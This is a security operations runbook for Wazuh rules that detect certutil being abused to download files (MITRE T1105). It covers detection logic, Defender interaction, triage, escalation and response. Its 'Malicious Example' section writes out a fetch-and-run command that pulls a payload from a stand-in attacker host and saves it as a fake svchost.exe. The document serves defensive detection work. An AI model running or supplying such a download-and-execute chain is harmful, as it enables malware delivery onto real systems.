# RUNBOOK: T1105 — Ingress Tool Transfer (certutil download)
**Rule IDs:** 101033 (via stock 92075, `.exe`/`.dll` downloads) / 101034 (any-extension certutil URL fetch)
**Level:** 12 (High) | **Tactic:** Command and Control
**Platform:** Windows | **Log Source:** Sysmon event 1 (process creation) -> Wazuh EventChannel

**Confidence:** 🟢 High (101033, 101034). Both fired live with real captured alerts: 101034 on 2026-12-05, 101033 on 2026-12-07 (the `-f` download needed a one-off Defender allow for `Trojan:Win32/Ceprolad.A`, removed right after). Time-to-detect measured on one clock from ubuntuai: 101034 0.90–1.01 s, 101033 0.85–5.61 s (wide because certutil waited on DNS before returning).

---

## Alert Summary
`certutil.exe` was used to pull a file from a URL. certutil is a signed, built-in Windows tool, which is
exactly why attackers abuse it (a "living-off-the-land binary") — `certutil -urlcache -f <url> <out>` or
`certutil -verifyctl -f -split <url>` downloads an attacker's tool onto the host without dropping an
obvious downloader. This maps to ATT&CK T1105, Ingress Tool Transfer.

## What Triggered It
- **101034 (level 12)** — a process whose PE `OriginalFileName` is `CertUtil.exe` ran with a URL
  (`http`/`https`/`ftp`) or the `-urlcache -f` / `-verifyctl` download form on its command line. Using
  `OriginalFileName` means a renamed `certutil.exe` still matches. A benign `certutil -urlcache *` cache
  listing is excluded, because a URL or the `-f` form is required.
- **101033 (level 12)** — the stock Wazuh rule 92075 already matched a certutil download whose command
  line ends in `.dll`/`.exe`; Tripwire enriches it with the T1105 tag and context.

## Detection Architecture Notes
- Both rules key on the **command line** (Sysmon event 1), so they fire on the attempt even if the
  download fails (no network, bad URL, or the fetch is blocked downstream).
- **Defender interaction (important):** on a host with Defender real-time protection, the `-urlcache -f`
  download is often blocked *before the process is created*, so no Sysmon event 1 is generated and these
  rules do not fire. That is good defense-in-depth, but it means endpoint AV can hide the event from
  Wazuh. Do not treat the absence of a T1105 alert as proof no download was attempted — check Defender's
  own log (events 1116/1117) too. On win11-workstation the block is `Trojan:Win32/Ceprolad.A`
  (ThreatID 2147726914), a command-line detection that stops the process before it starts.
- 101034 covers the extensions stock 92075 misses (downloads saved as `.txt`, `.log`, `.tmp` or no
  extension, then renamed).
- Related LOLBins (curl, wget, bitsadmin) are not covered yet — see the roadmap.

## False Positive Scenarios
- Rare administrative or scripted use of certutil to retrieve a certificate or CTL from a URL.
- Software that legitimately wraps certutil for certificate retrieval (confirm the URL and the parent process).

## Triage Steps
1. Read `win.eventdata.commandLine`: what URL, and where is the file being written (a temp or
   user-writable folder is a strong signal)?
2. Read `parentImage` / `parentCommandLine`: what launched certutil — a shell, an Office app, a macro, a
   remote-access tool?
3. Read `win.eventdata.user` and `integrityLevel`: who ran it, and at what privilege?
4. If the download wrote a file, find it (Sysmon event 11 for the output path) and check the file: hash,
   signature, and whether it was later executed (a child process from that path).
5. Check Defender's log around the same time (events 1116/1117): did AV block or allow the download?
6. Correlate with earlier activity on the host — a download usually follows initial access and precedes
   execution or persistence.

## Malicious Example
Pull a payload with the built-in tool, then run it:

    certutil -urlcache -f http://attacker/payload.txt C:\Users\Public\svchost.exe   (download — 101034 / 101033)
    C:\Users\Public\svchost.exe                                                     (execute — follow-on)

The download is caught by 101034 (or 101033 if the command line ends in `.exe`); the follow-on execution
would surface through other Tripwire/stock rules.

## Escalation Criteria
Escalate immediately if:
- The output path is a temp/user-writable folder, or the file is later executed
- The parent is a shell, Office app, script host, or remote-management tool
- The URL is an IP address, a non-standard port, or a known-bad host
- The activity follows phishing, initial access, or another Tripwire alert on the host

## Response (confirmed malicious)
1. Isolate the host; quarantine the downloaded file and record its hash.
2. Determine whether it executed and what it did; hunt for the same URL or file on other agents.
3. Block the URL/host at the perimeter.

## References
- https://attack.mitre.org/techniques/T1105/
- https://lolbas-project.github.io/lolbas/Binaries/Certutil/
- Atomic Red Team T1105; validated 2026-12-05 (see `validation/art_test.md`)
